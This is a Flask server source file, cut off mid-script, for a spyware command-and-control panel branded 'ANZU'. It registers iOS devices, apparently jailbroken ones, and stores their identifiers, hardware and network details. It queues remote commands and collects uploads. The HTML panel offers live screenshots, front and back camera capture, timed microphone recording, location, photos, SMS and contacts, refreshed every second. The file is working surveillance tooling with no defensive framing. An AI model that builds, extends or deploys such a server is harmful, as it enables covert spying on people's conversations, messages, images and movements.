from flask import Flask, request, abort, jsonify, render_template_string, send_from_directory
import sqlite3
import json
import os
from datetime import datetime

app = Flask(__name__)
UPLOAD_FOLDER = 'uploads'
STATIC_FOLDER = 'static'
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
os.makedirs(STATIC_FOLDER, exist_ok=True)

def init_db():
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS clients (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            udid TEXT UNIQUE,
            device_data TEXT,
            memory_data TEXT,
            storage_data TEXT,
            hardware_data TEXT,
            battery_data TEXT,
            jailbreak_data TEXT,
            network_data TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS commands (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            serial_number TEXT,
            command TEXT,
            executed INTEGER DEFAULT 0,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/client')
def client():
    return 'Client Route'

@app.route('/client/command/<serial_number>')
def client_command(serial_number):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    
    cursor.execute('''
        SELECT id, command FROM commands 
        WHERE serial_number = ? AND executed = 0
        ORDER BY created_at ASC
        LIMIT 1
    ''', (serial_number,))
    
    result = cursor.fetchone()
    
    if result:
        command_id, command = result
        cursor.execute('UPDATE commands SET executed = 1, command = "" WHERE id = ?', (command_id,))
        conn.commit()
        conn.close()
        return jsonify({'command': command}), 200
    else:
        conn.close()
        return jsonify({'command': None}), 200

@app.route('/client/register', methods=['POST'])
def client_register():
    data = request.get_json()
    
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    
    try:
        cursor.execute('''
            INSERT INTO clients (udid, device_data, memory_data, storage_data, hardware_data, battery_data, jailbreak_data, network_data)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (
            data['device']['udid'],
            json.dumps(data['device']),
            json.dumps(data['memory']),
            json.dumps(data['storage']),
            json.dumps(data['hardware']),
            json.dumps(data['battery']),
            json.dumps(data['jailbreak']),
            json.dumps(data['network'])
        ))
        conn.commit()
        conn.close()
        return jsonify({'status': 'success'}), 201
    except sqlite3.IntegrityError:
        conn.close()
        return jsonify({'status': 'error', 'message': 'Device already registered'}), 400
    except Exception as e:
        conn.close()
        return jsonify({'status': 'error', 'message': str(e)}), 400



@app.route('/client/upload/<client_id>/<command>/<filename>', methods=['POST'])
def upload_file(client_id, command, filename):
    file_ext = os.path.splitext(filename)[1]
    timestamp = datetime.now().strftime('%Y-%m-%d_%H-%M-%S')
    new_filename = f"{timestamp}{file_ext}"
    
    if request.files:
        file = list(request.files.values())[0]
    elif request.data:
        upload_path = os.path.join(UPLOAD_FOLDER, client_id, command)
        os.makedirs(upload_path, exist_ok=True)
        file_path = os.path.join(upload_path, new_filename)
        with open(file_path, 'wb') as f:
            f.write(request.data)
        
        # Clear microphone command if this is a mic upload
        if command.startswith('mic-'):
            conn = sqlite3.connect('database.db')
            cursor = conn.cursor()
            cursor.execute('UPDATE commands SET executed = 1, command = "" WHERE serial_number = ? AND command = ? AND executed = 0', (client_id, command))
            conn.commit()
            conn.close()
        
        return jsonify({'status': 'success', 'path': file_path}), 201
    else:
        return jsonify({'status': 'error', 'message': 'No file provided'}), 400
    
    upload_path = os.path.join(UPLOAD_FOLDER, client_id, command)
    os.makedirs(upload_path, exist_ok=True)
    
    file_path = os.path.join(upload_path, new_filename)
    file.save(file_path)
    
    # Clear microphone command if this is a mic upload
    if command.startswith('mic-'):
        conn = sqlite3.connect('database.db')
        cursor = conn.cursor()
        cursor.execute('UPDATE commands SET executed = 1, command = "" WHERE serial_number = ? AND command = ? AND executed = 0', (client_id, command))
        conn.commit()
        conn.close()
    
    return jsonify({'status': 'success', 'path': file_path}), 201


@app.route('/control-panel')
def control_panel():
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute('SELECT device_data FROM clients')
    results = cursor.fetchall()
    conn.close()
    
    devices = []
    for row in results:
        device_data = json.loads(row[0])
        devices.append({
            'serial_number': device_data['serial_number'],
            'device_name': device_data['device_name'],
            'device_model': device_data['device_model'],
            'product_type': device_data['product_type'],
            'system_name': device_data['system_name'],
            'system_version': device_data['system_version']
        })
    
    html = '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Control Panel</title>
        <style>
            body { 
                font-family: 'Segoe UI', Arial, sans-serif; 
                padding: 0; 
                margin: 0;
                background: linear-gradient(135deg, #0a0e0d 0%, #1a2f23 50%, #0f1f1a 100%);
                min-height: 100vh;
                color: #00ff88;
            }
            .header {
                background: linear-gradient(135deg, rgba(0, 0, 0, 0.9) 0%, rgba(13, 40, 24, 0.95) 100%);
                border-bottom: 2px solid #00ff88;
                box-shadow: 0 4px 20px rgba(0, 255, 136, 0.3);
                padding: 0;
                position: sticky;
                top: 0;
                z-index: 999;
                backdrop-filter: blur(10px);
            }
            .header-content {
                max-width: 1400px;
                margin: 0 auto;
                padding: 20px 40px;
                display: flex;
                align-items: center;
                justify-content: space-between;
            }
            .logo-section {
                display: flex;
                align-items: center;
                gap: 25px;
            }
            .logo {
                width: 80px;
                height: 80px;
                border-radius: 15px;
                border: 3px solid #00ff88;
                box-shadow: 0 0 30px rgba(0, 255, 136, 0.8), 0 0 60px rgba(0, 255, 136, 0.4);
                object-fit: cover;
                transition: all 0.3s ease;
                background: rgba(0, 0, 0, 0.5);
                padding: 5px;
            }
            .logo:hover {
                transform: scale(1.05) rotate(2deg);
                box-shadow: 0 0 40px rgba(0, 255, 136, 1), 0 0 80px rgba(0, 255, 136, 0.6);
            }
            .brand {
                display: flex;
                flex-direction: column;
            }
            .brand-name {
                font-size: 2em;
                font-weight: bold;
                color: #00ff88;
                text-shadow: 0 0 15px rgba(0, 255, 136, 0.7);
                letter-spacing: 2px;
            }
            .brand-tagline {
                font-size: 0.85em;
                color: #00cc6a;
                opacity: 0.9;
                letter-spacing: 1px;
            }
            .status-bar {
                display: flex;
                gap: 25px;
                align-items: center;
            }
            .status-item {
                display: flex;
                flex-direction: column;
                align-items: center;
                padding: 10px 20px;
                background: rgba(0, 255, 136, 0.1);
                border-radius: 8px;
                border: 1px solid rgba(0, 255, 136, 0.3);
            }
            .status-value {
                font-size: 1.5em;
                font-weight: bold;
                color: #00ff88;
            }
            .status-label {
                font-size: 0.75em;
                color: #00cc6a;
                margin-top: 2px;
            }
            .status-indicator {
                width: 12px;
                height: 12px;
                border-radius: 50%;
                background: #00ff88;
                animation: pulse 2s infinite;
                box-shadow: 0 0 10px #00ff88;
            }
            @keyframes pulse {
                0%, 100% { opacity: 1; transform: scale(1); }
                50% { opacity: 0.6; transform: scale(1.2); }
            }
            .container {
                max-width: 1400px;
                margin: 0 auto;
                padding: 40px 40px;
            }
            .section-title {
                color: #00ff88;
                font-size: 1.8em;
                margin-bottom: 25px;
                padding-bottom: 15px;
                border-bottom: 2px solid rgba(0, 255, 136, 0.3);
                display: flex;
                align-items: center;
                gap: 15px;
            }
            .section-title::before {
                content: '■';
                font-size: 0.8em;
                color: #00ff88;
            }
            .device-list { 
                list-style: none; 
                padding: 0; 
                display: grid;
                gap: 18px;
                grid-template-columns: repeat(auto-fill, minmax(500px, 1fr));
            }
            .device-item { 
                padding: 25px; 
                background: linear-gradient(145deg, rgba(13, 40, 24, 0.6), rgba(10, 30, 18, 0.8));
                border: 2px solid rgba(0, 255, 136, 0.4);
                border-radius: 12px;
                cursor: pointer;
                transition: all 0.3s ease;
                color: #00ff88;
                font-size: 1.05em;
                box-shadow: 0 6px 20px rgba(0, 0, 0, 0.4);
                display: flex;
                align-items: center;
                gap: 20px;
                position: relative;
                overflow: hidden;
            }
            .device-item::before {
                content: '';
                position: absolute;
                top: 0;
                left: -100%;
                width: 100%;
                height: 100%;
                background: linear-gradient(90deg, transparent, rgba(0, 255, 136, 0.1), transparent);
                transition: left 0.5s;
            }
            .device-item:hover::before {
                left: 100%;
            }
            .device-item:hover { 
                background: linear-gradient(145deg, rgba(13, 40, 24, 0.8), rgba(10, 30, 18, 0.9));
                transform: translateY(-3px);
                box-shadow: 0 8px 30px rgba(0, 255, 136, 0.4);
                border-color: #00ff88;
            }
            .device-status {
                position: absolute;
                top: 10px;
                right: 10px;
                width: 10px;
                height: 10px;
                border-radius: 50%;
                background: #00ff88;
                animation: pulse 2s infinite;
                box-shadow: 0 0 10px #00ff88;
            }
            .apple-logo {
                font-size: 2.5em;
                filter: drop-shadow(0 0 10px rgba(0, 255, 136, 0.5));
            }
            .device-info {
                flex: 1;
            }
            .device-main {
                font-weight: bold;
                font-size: 1.2em;
                margin-bottom: 5px;
            }
            .device-details {
                font-size: 0.9em;
                color: #00cc6a;
                opacity: 0.9;
            }
            .context-menu { 
                display: none; 
                position: absolute; 
                background: linear-gradient(145deg, #1a3a2e, #0d2818);
                border: 2px solid #00ff88;
                border-radius: 8px;
                box-shadow: 0 8px 25px rgba(0, 255, 136, 0.3);
                overflow: visible;
            }
            .context-menu div { 
                padding: 12px 25px; 
                cursor: pointer; 
                color: #00ff88;
                transition: all 0.2s ease;
            }
            .context-menu div:hover { 
                background: #00ff88;
                color: #0d2818;
            }
            .info-window {
                display: none;
                position: fixed;
                background: linear-gradient(145deg, #1a3a2e, #0d2818);
                border: 2px solid #00ff88;
                border-radius: 10px;
                box-shadow: 0 10px 40px rgba(0, 255, 136, 0.4);
                min-width: 500px;
                max-width: 800px;
                max-height: 80vh;
                overflow: auto;
                z-index: 1000;
            }
            .info-header {
                background: linear-gradient(90deg, #00ff88, #00cc6a);
                color: #0d2818;
                padding: 15px 20px;
                cursor: move;
                display: flex;
                justify-content: space-between;
                align-items: center;
                border-radius: 8px 8px 0 0;
                font-weight: bold;
            }
            .info-close {
                background: #0d2818;
                color: #00ff88;
                border: none;
                border-radius: 5px;
                padding: 5px 15px;
                cursor: pointer;
                font-size: 1.2em;
                transition: all 0.2s ease;
            }
            .info-close:hover {
                background: #ff0055;
                color: white;
            }
            .info-content {
                padding: 20px;
                color: #00ff88;
            }
            .info-section {
                margin-bottom: 20px;
                padding: 15px;
                background: rgba(0, 255, 136, 0.05);
                border-radius: 5px;
                border-left: 3px solid #00ff88;
            }
            .info-section h3 {
                margin-top: 0;
                color: #00ff88;
                text-shadow: 0 0 10px rgba(0, 255, 136, 0.5);
            }
            .info-section p {
                margin: 5px 0;
                line-height: 1.6;
            }
            .info-label {
                color: #00cc6a;
                font-weight: bold;
            }
            .screenshot-window {
                display: none;
                position: fixed;
                background: linear-gradient(145deg, #1a3a2e, #0d2818);
                border: 2px solid #00ff88;
                border-radius: 10px;
                box-shadow: 0 10px 40px rgba(0, 255, 136, 0.4);
                z-index: 1000;
                resize: both;
                overflow: hidden;
            }
            .screenshot-header {
                background: linear-gradient(90deg, #00ff88, #00cc6a);
                color: #0d2818;
                padding: 15px 20px;
                cursor: move;
                display: flex;
                justify-content: space-between;
                align-items: center;
                border-radius: 8px 8px 0 0;
                font-weight: bold;
            }
            .screenshot-content {
                padding: 20px;
                text-align: center;
                max-height: 80vh;
                overflow: auto;
            }
            .screenshot-content img {
                max-width: 100%;
                height: auto;
                border-radius: 5px;
                box-shadow: 0 4px 15px rgba(0, 255, 136, 0.2);
            }
            .screenshot-loading {
                color: #00ff88;
                font-size: 1.2em;
                padding: 40px;
            }
            .submenu {
                display: none;
                position: absolute;
                left: 100%;
                top: 0;
                background: linear-gradient(145deg, #1a3a2e, #0d2818);
                border: 2px solid #00ff88;
                border-radius: 8px;
                box-shadow: 0 8px 25px rgba(0, 255, 136, 0.3);
                overflow: hidden;
                margin-left: 5px;
            }
            .submenu div {
                padding: 12px 25px;
                cursor: pointer;
                color: #00ff88;
                transition: all 0.2s ease;
                white-space: nowrap;
            }
            .submenu div:hover {
                background: #1a3a2e;
                color: #00ff88;
            }
            .has-submenu {
                position: relative;
            }
            .has-submenu:after {
                content: ' ▶';
                float: right;
                margin-left: 10px;
            }
        </style>
    </head>
    <body>
        <div class="header">
            <div class="header-content">
                <div class="logo-section">
                    <img src="/static/anzu.jpg" alt="Anzu" class="logo" onerror="this.style.display='none'">
                    <div class="brand">
                        <div class="brand-name">ANZU</div>
                        <div class="brand-tagline">Advanced Device Monitoring System</div>
                    </div>
                </div>
                <div class="status-bar">
                    <div class="status-item">
                        <div class="status-value" id="deviceCount">{{ devices|length }}</div>
                        <div class="status-label">ACTIVE DEVICES</div>
                    </div>
                    <div class="status-item">
                        <div class="status-indicator"></div>
                        <div class="status-label">ONLINE</div>
                    </div>
                </div>
            </div>
        </div>
        <div class="container">
            <div class="section-title">Connected Devices</div>
            <ul class="device-list" id="deviceList">
                {% for device in devices %}
                <li class="device-item" data-serial="{{ device.serial_number }}">
                    <div class="device-status"></div>
                    <div class="apple-logo"></div>
                    <div class="device-info">
                        <div class="device-main">{{ device.device_name }} - {{ device.device_model }}</div>
                        <div class="device-details">
                            {{ device.product_type }} | {{ device.system_name }} {{ device.system_version }} | SN: {{ device.serial_number }}
                        </div>
                    </div>
                </li>
                {% endfor %}
            </ul>
        </div>
        
        <div class="info-window" id="infoWindow">
            <div class="info-header" id="infoHeader">
                <span>Device Information</span>
                <button class="info-close" onclick="closeInfoWindow()">×</button>
            </div>
            <div class="info-content" id="infoContent"></div>
        </div>
        
        <div class="screenshot-window" id="screenshotWindow">
            <div class="screenshot-header" id="screenshotHeader">
                <span>Live Screenshot</span>
                <button class="info-close" onclick="closeScreenshotWindow()">×</button>
            </div>
            <div class="screenshot-content" id="screenshotContent">
                <div class="screenshot-loading">Loading screenshot...</div>
            </div>
        </div>
        
        <div class="screenshot-window" id="cameraWindow">
            <div class="screenshot-header" id="cameraHeader">
                <span>Live Camera</span>
                <button class="info-close" onclick="closeCameraWindow()">×</button>
            </div>
            <div class="screenshot-content" id="cameraContent">
                <div class="screenshot-loading">Loading camera...</div>
            </div>
        </div>
        
        <div class="screenshot-window" id="micWindow">
            <div class="screenshot-header" id="micHeader">
                <span>Microphone Recording</span>
                <button class="info-close" onclick="closeMicWindow()">×</button>
            </div>
            <div class="screenshot-content" id="micContent">
                <div class="screenshot-loading">Waiting for recording...</div>
            </div>
        </div>
        
        <div class="screenshot-window" id="locationWindow">
            <div class="screenshot-header" id="locationHeader">
                <span>Device Location</span>
                <button class="info-close" onclick="closeLocationWindow()">×</button>
            </div>
            <div class="screenshot-content" id="locationContent">
                <div class="screenshot-loading">Waiting for location...</div>
            </div>
        </div>
        
        <div class="screenshot-window" id="imagesWindow">
            <div class="screenshot-header" id="imagesHeader">
                <span>Device Images</span>
                <button class="info-close" onclick="closeImagesWindow()">×</button>
            </div>
            <div class="screenshot-content" id="imagesContent">
                <div class="screenshot-loading">Loading images...</div>
            </div>
        </div>
        
        <div class="context-menu" id="contextMenu">
            <div data-action="info">Get Info</div>
            <div data-action="screenshot">Screenshot</div>
            <div data-action="mic">Microphone</div>
            <div class="has-submenu" data-action="camera">Camera
                <div class="submenu" id="cameraSubmenu">
                    <div data-camera="front">Front Camera</div>
                    <div data-camera="back">Back Camera</div>
                </div>
            </div>
            <div data-action="location">Location</div>
            <div data-action="images">Images</div>
            <div data-action="sms">SMS</div>
            <div data-action="contacts">Contacts</div>
        </div>
        
        <script>
            let selectedSerial = null;
            const contextMenu = document.getElementById('contextMenu');
            
            document.querySelectorAll('.device-item').forEach(item => {
                item.addEventListener('contextmenu', (e) => {
                    e.preventDefault();
                    selectedSerial = item.dataset.serial;
                    contextMenu.style.display = 'block';
                    contextMenu.style.left = e.pageX + 'px';
                    contextMenu.style.top = e.pageY + 'px';
                });
            });
            
            const cameraMenuItem = document.querySelector('[data-action="camera"]');
            const cameraSubmenu = document.getElementById('cameraSubmenu');
            
            document.addEventListener('click', () => {
                contextMenu.style.display = 'none';
                if (cameraSubmenu) cameraSubmenu.style.display = 'none';
            });
            
            if (cameraMenuItem && cameraSubmenu) {
                cameraMenuItem.addEventListener('mouseenter', () => {
                    cameraSubmenu.style.display = 'block';
                });
                
                cameraMenuItem.addEventListener('mouseleave', (e) => {
                    if (!cameraSubmenu.contains(e.relatedTarget)) {
                        setTimeout(() => {
                            if (!cameraSubmenu.matches(':hover')) {
                                cameraSubmenu.style.display = 'none';
                            }
                        }, 100);
                    }
                });
                
                cameraSubmenu.addEventListener('mouseleave', () => {
                    cameraSubmenu.style.display = 'none';
                });
            }
            
            document.querySelectorAll('.context-menu > div:not(.has-submenu)').forEach(item => {
                item.addEventListener('click', async (e) => {
                    const action = item.dataset.action;
                    
                    if (action === 'info') {
                        const response = await fetch('/control-panel/device-info/' + selectedSerial);
                        const data = await response.json();
                        showInfoWindow(data);
                    } else if (action === 'screenshot') {
                        showScreenshotWindow(selectedSerial);
                    } else if (action === 'mic') {
                        const seconds = prompt('How many seconds do you want to listen?', '10');
                        if (seconds && !isNaN(seconds) && seconds > 0) {
                            const response = await fetch('/control-panel/api', {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({ serial_number: selectedSerial, action: 'mic-' + seconds })
                            });
                            const result = await response.json();
                            showMicWindow(selectedSerial, seconds);
                        }
                    } else if (action === 'location') {
                        showLocationWindow(selectedSerial);
                    } else if (action === 'images') {
                        showImagesWindow(selectedSerial);
                    } else {
                        const response = await fetch('/control-panel/api', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ serial_number: selectedSerial, action: action })
                        });
                        const result = await response.json();
                        alert('Command sent: ' + action + ' to ' + selectedSerial);
                    }
                });
            });
            
            if (cameraMenuItem) {
                cameraMenuItem.addEventListener('click', (e) => {
                    e.preventDefault();
                    e.stopPropagation();
                });
            }
            
            document.querySelectorAll('#cameraSubmenu div').forEach(item => {
                item.addEventListener('click', (e) => {
                    e.stopPropagation();
                    const camera = item.dataset.camera;
                    showCameraWindow(selectedSerial, camera);
                    contextMenu.style.display = 'none';
                    if (cameraSubmenu) cameraSubmenu.style.display = 'none';
                });
            });
            
            function showInfoWindow(data) {
                const content = document.getElementById('infoContent');
                content.innerHTML = `
                    <div class="info-section">
                        <h3>Device</h3>
                        <p><span class="info-label">Serial Number:</span> ${data.device.serial_number}</p>
                        <p><span class="info-label">Name:</span> ${data.device.device_name}</p>
                        <p><span class="info-label">Model:</span> ${data.device.device_model}</p>
                        <p><span class="info-label">Product:</span> ${data.device.product_type}</p>
                        <p><span class="info-label">System:</span> ${data.device.system_name} ${data.device.system_version}</p>
                        <p><span class="info-label">Build:</span> ${data.device.build_version}</p>
                        <p><span class="info-label">UDID:</span> ${data.device.udid}</p>
                        <p><span class="info-label">Region:</span> ${data.device.region_code}</p>
                    </div>
                    <div class="info-section">
                        <h3>Hardware</h3>
                        <p><span class="info-label">Machine:</span> ${data.hardware.machine}</p>
                        <p><span class="info-label">Architecture:</span> ${data.hardware.cpu_architecture}</p>
                        <p><span class="info-label">CPU Cores:</span> ${data.hardware.cpu_cores}</p>
                        <p><span class="info-label">Chip ID:</span> ${data.hardware.chip_id}</p>
                        <p><span class="info-label">Board ID:</span> ${data.hardware.board_id}</p>
                        <p><span class="info-label">Screen:</span> ${data.hardware.screen_resolution.width}x${data.hardware.screen_resolution.height} @${data.hardware.screen_resolution.scale}x</p>
                    </div>
                    <div class="info-section">
                        <h3>Memory</h3>
                        <p><span class="info-label">Total RAM:</span> ${data.memory.total_ram_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Used RAM:</span> ${data.memory.used_ram_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Free RAM:</span> ${data.memory.free_ram_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Page Size:</span> ${data.memory.page_size_bytes} bytes</p>
                    </div>
                    <div class="info-section">
                        <h3>Storage</h3>
                        <p><span class="info-label">Total:</span> ${data.storage.total_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Used:</span> ${data.storage.used_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Free:</span> ${data.storage.free_gb.toFixed(2)} GB</p>
                        <p><span class="info-label">Usage:</span> ${data.storage.usage_percentage.toFixed(2)}%</p>
                    </div>
                    <div class="info-section">
                        <h3>Battery</h3>
                        <p><span class="info-label">Level:</span> ${data.battery.battery_level_percentage}%</p>
                        <p><span class="info-label">Health:</span> ${data.battery.battery_health}%</p>
                        <p><span class="info-label">State:</span> ${data.battery.battery_state}</p>
                    </div>
                    <div class="info-section">
                        <h3>Jailbreak</h3>
                        <p><span class="info-label">Rootless:</span> ${data.jailbreak.rootless_jailbreak ? 'Yes' : 'No'}</p>
                        <p><span class="info-label">Root Path:</span> ${data.jailbreak.jailbreak_root}</p>
                        <p><span class="info-label">Kernel:</span> ${data.jailbreak.kernel_version}</p>
                        <p><span class="info-label">Tools:</span> ${data.jailbreak.installed_tools.join(', ')}</p>
                    </div>
                    <div class="info-section">
                        <h3>Network</h3>
                        <p><span class="info-label">Carrier:</span> ${data.network.carrier_name}</p>
                        <p><span class="info-label">Country:</span> ${data.network.iso_country_code}</p>
                        <p><span class="info-label">MCC:</span> ${data.network.mobile_country_code}</p>
                        <p><span class="info-label">MNC:</span> ${data.network.mobile_network_code}</p>
                        <p><span class="info-label">WiFi MAC:</span> ${data.network.wifi_mac_address}</p>
                        <p><span class="info-label">Bluetooth:</span> ${data.network.bluetooth_address}</p>
                    </div>
                `;
                document.getElementById('infoWindow').style.display = 'block';
                centerWindow();
            }
            
            function closeInfoWindow() {
                document.getElementById('infoWindow').style.display = 'none';
            }
            
            function centerWindow() {
                const win = document.getElementById('infoWindow');
                win.style.left = (window.innerWidth - win.offsetWidth) / 2 + 'px';
                win.style.top = '50px';
            }
            
            let isDragging = false;
            let currentX, currentY, initialX, initialY;
            const header = document.getElementById('infoHeader');
            const infoWindow = document.getElementById('infoWindow');
            
            header.addEventListener('mousedown', (e) => {
                isDragging = true;
                initialX = e.clientX - infoWindow.offsetLeft;
                initialY = e.clientY - infoWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDragging) {
                    e.preventDefault();
                    currentX = e.clientX - initialX;
                    currentY = e.clientY - initialY;
                    infoWindow.style.left = currentX + 'px';
                    infoWindow.style.top = currentY + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDragging = false;
            });
            
            let screenshotInterval = null;
            let currentScreenshotSerial = null;
            let lastScreenshotUrl = null;
            
            function showScreenshotWindow(serial) {
                currentScreenshotSerial = serial;
                document.getElementById('screenshotWindow').style.display = 'block';
                centerScreenshotWindow();
                
                document.getElementById('screenshotContent').innerHTML = 
                    '<img id="screenshotImg" style="max-width: 100%; height: auto; border-radius: 5px; box-shadow: 0 4px 15px rgba(0, 255, 136, 0.2);" alt="Screenshot">';
                
                sendScreenshotCommand();
                updateScreenshot();
                screenshotInterval = setInterval(() => {
                    sendScreenshotCommand();
                    updateScreenshot();
                }, 1000);
            }
            
            function sendScreenshotCommand() {
                fetch('/control-panel/api', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentScreenshotSerial, action: 'screenshot' })
                });
            }
            
            function updateScreenshot() {
                fetch('/control-panel/latest-screenshot/' + currentScreenshotSerial)
                    .then(response => response.json())
                    .then(data => {
                        if (data.screenshot && data.screenshot !== lastScreenshotUrl) {
                            lastScreenshotUrl = data.screenshot;
                            const img = document.getElementById('screenshotImg');
                            if (img) {
                                img.src = data.screenshot + '?t=' + Date.now();
                            }
                        }
                    });
            }
            
            function closeScreenshotWindow() {
                document.getElementById('screenshotWindow').style.display = 'none';
                clearInterval(screenshotInterval);
                lastScreenshotUrl = null;
                
                fetch('/control-panel/stop-command', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentScreenshotSerial, action: 'screenshot' })
                });
                
                currentScreenshotSerial = null;
            }
            
            function centerScreenshotWindow() {
                const win = document.getElementById('screenshotWindow');
                const width = Math.min(window.innerWidth * 0.9, 1200);
                const height = window.innerHeight * 0.9;
                win.style.width = width + 'px';
                win.style.height = height + 'px';
                win.style.left = (window.innerWidth - width) / 2 + 'px';
                win.style.top = (window.innerHeight - height) / 2 + 'px';
            }
            
            const screenshotHeader = document.getElementById('screenshotHeader');
            const screenshotWindow = document.getElementById('screenshotWindow');
            let isDraggingScreenshot = false;
            let screenshotInitialX, screenshotInitialY;
            
            screenshotHeader.addEventListener('mousedown', (e) => {
                isDraggingScreenshot = true;
                screenshotInitialX = e.clientX - screenshotWindow.offsetLeft;
                screenshotInitialY = e.clientY - screenshotWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDraggingScreenshot) {
                    e.preventDefault();
                    screenshotWindow.style.left = (e.clientX - screenshotInitialX) + 'px';
                    screenshotWindow.style.top = (e.clientY - screenshotInitialY) + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDraggingScreenshot = false;
            });
            
            let cameraInterval = null;
            let currentCameraSerial = null;
            let currentCameraType = null;
            let lastCameraUrl = null;
            
            function showCameraWindow(serial, cameraType) {
                currentCameraSerial = serial;
                currentCameraType = cameraType;
                document.getElementById('cameraWindow').style.display = 'block';
                centerCameraWindow();
                
                document.getElementById('cameraContent').innerHTML = 
                    '<img id="cameraImg" style="max-width: 100%; height: auto; border-radius: 5px; box-shadow: 0 4px 15px rgba(0, 255, 136, 0.2);" alt="Camera">';
                
                sendCameraCommand();
                updateCamera();
                cameraInterval = setInterval(() => {
                    sendCameraCommand();
                    updateCamera();
                }, 1000);
            }
            
            function sendCameraCommand() {
                fetch('/control-panel/api', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentCameraSerial, action: 'camera_' + currentCameraType })
                });
            }
            
            function updateCamera() {
                fetch('/control-panel/latest-camera/' + currentCameraSerial + '/' + currentCameraType)
                    .then(response => response.json())
                    .then(data => {
                        if (data.camera && data.camera !== lastCameraUrl) {
                            lastCameraUrl = data.camera;
                            const img = document.getElementById('cameraImg');
                            if (img) {
                                img.src = data.camera + '?t=' + Date.now();
                            }
                        }
                    });
            }
            
            function closeCameraWindow() {
                document.getElementById('cameraWindow').style.display = 'none';
                clearInterval(cameraInterval);
                lastCameraUrl = null;
                
                fetch('/control-panel/stop-command', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentCameraSerial, action: 'camera_' + currentCameraType })
                });
                
                currentCameraSerial = null;
                currentCameraType = null;
            }
            
            function centerCameraWindow() {
                const win = document.getElementById('cameraWindow');
                const width = Math.min(window.innerWidth * 0.9, 1200);
                const height = window.innerHeight * 0.9;
                win.style.width = width + 'px';
                win.style.height = height + 'px';
                win.style.left = (window.innerWidth - width) / 2 + 'px';
                win.style.top = (window.innerHeight - height) / 2 + 'px';
            }
            
            const cameraHeader = document.getElementById('cameraHeader');
            const cameraWindow = document.getElementById('cameraWindow');
            let isDraggingCamera = false;
            let cameraInitialX, cameraInitialY;
            
            cameraHeader.addEventListener('mousedown', (e) => {
                isDraggingCamera = true;
                cameraInitialX = e.clientX - cameraWindow.offsetLeft;
                cameraInitialY = e.clientY - cameraWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDraggingCamera) {
                    e.preventDefault();
                    cameraWindow.style.left = (e.clientX - cameraInitialX) + 'px';
                    cameraWindow.style.top = (e.clientY - cameraInitialY) + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDraggingCamera = false;
            });
            
            let micInterval = null;
            let currentMicSerial = null;
            let currentMicSeconds = null;
            let lastMicRecordings = [];
            
            function showMicWindow(serial, seconds) {
                currentMicSerial = serial;
                currentMicSeconds = seconds;
                lastMicRecordings = [];
                document.getElementById('micWindow').style.display = 'block';
                centerMicWindow();
                
                document.getElementById('micContent').innerHTML = 
                    '<div class="screenshot-loading">Waiting for ' + seconds + ' seconds recording...</div>';
                
                updateMicRecording();
                micInterval = setInterval(updateMicRecording, 2000);
            }
            
            function updateMicRecording() {
                fetch('/control-panel/latest-mic/' + currentMicSerial)
                    .then(response => response.json())
                    .then(data => {
                        if (data.recordings && data.recordings.length > 0) {
                            // Check if recordings have changed
                            const recordingPaths = data.recordings.map(r => r.path).join(',');
                            const lastPaths = lastMicRecordings.map(r => r.path).join(',');
                            
                            if (recordingPaths !== lastPaths) {
                                lastMicRecordings = data.recordings;
                                
                                let html = '<div style="color: #00ff88;">';
                                html += '<div style="font-size: 1.3em; margin-bottom: 20px; padding: 20px; background: rgba(0, 255, 136, 0.1); border-radius: 8px; border: 2px solid #00ff88;">';
                                html += '<div style="font-weight: bold; margin-bottom: 12px; color: #00ff88;">Latest Recording</div>';
                                html += '<div style="font-weight: bold; margin-bottom: 10px; color: #00cc6a;">' + data.recordings[0].filename + '</div>';
                                html += '<audio controls style="width: 100%; margin: 10px 0;"><source src="' + data.recordings[0].path + '" type="audio/mpeg">Your browser does not support audio.</audio>';
                                html += '</div>';
                                
                                if (data.recordings.length > 1) {
                                    html += '<div style="margin-top: 20px; padding-top: 20px; border-top: 1px solid rgba(0, 255, 136, 0.3);">';
                                    html += '<div style="font-weight: bold; margin-bottom: 15px;">Previous Recordings</div>';
                                    for (let i = 1; i < data.recordings.length; i++) {
                                        let rec = data.recordings[i];
                                        html += '<div style="margin: 15px 0; padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px; border-left: 3px solid #00ff88;">';
                                        html += '<div style="font-weight: bold; margin-bottom: 8px;">' + rec.filename + '</div>';
